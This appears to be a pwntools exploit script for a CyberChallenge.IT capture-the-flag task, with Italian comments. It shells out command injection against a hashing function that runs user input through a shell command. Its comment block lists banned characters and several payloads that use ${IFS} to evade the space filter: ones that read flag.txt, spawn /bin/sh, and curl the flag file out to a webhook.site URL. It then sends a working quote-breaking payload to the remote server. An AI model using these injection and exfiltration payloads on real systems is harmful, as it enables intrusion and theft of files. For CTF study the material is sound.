#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template inverting_sha256_4fap
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'inverting_sha256_4fap')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("sha256.challs.cyberchallenge.it", 9403)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        PIE enabled
# FORTIFY:    Enabled
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No

'''
BANNED:
>>> chr(39)
"'"
>>> chr(32)
' '
>>> chr(9)
'\t'
>>> chr(42)
'*'
>>> chr(63)
'?'

PAYLOADS:
CCIT{$(curl${IFS-d$IFS@./flag.txt$IFShttps://webhook.site/aa19f1b4-c797-4b3e-b4be-601347dcafcc)}
CCIT{$(cat flag.txt)}
CCIT{$(/bin/sh)}
CCIT{$(cat${IFS}./flag.txt${IFS}2>&1${IFS}>>${IFS}$LOG)}    Potenzialmente spammava file ma shh
CCIT{$(cat${IFS}./flag.txt);}#}
CCIT{$(cat${IFS}flag.txt)"${IFS};#}         // FUNZIONA
CCIT{";cat${IFS}flag.txt#}                  // FUNZIONA

HASHING FUNC:
echo -n \"%s\" | sha256sum | cut -f 1 -d \\ 
'''


# Faccio una command injection perchè la funzione di hashing viene eseguita come un comando effettivamente
payload = b'CCIT{";cat${IFS}flag.txt;#}'
io = start()

print(io.recvuntil(b"Input: "))

io.sendline(payload)


io.interactive()

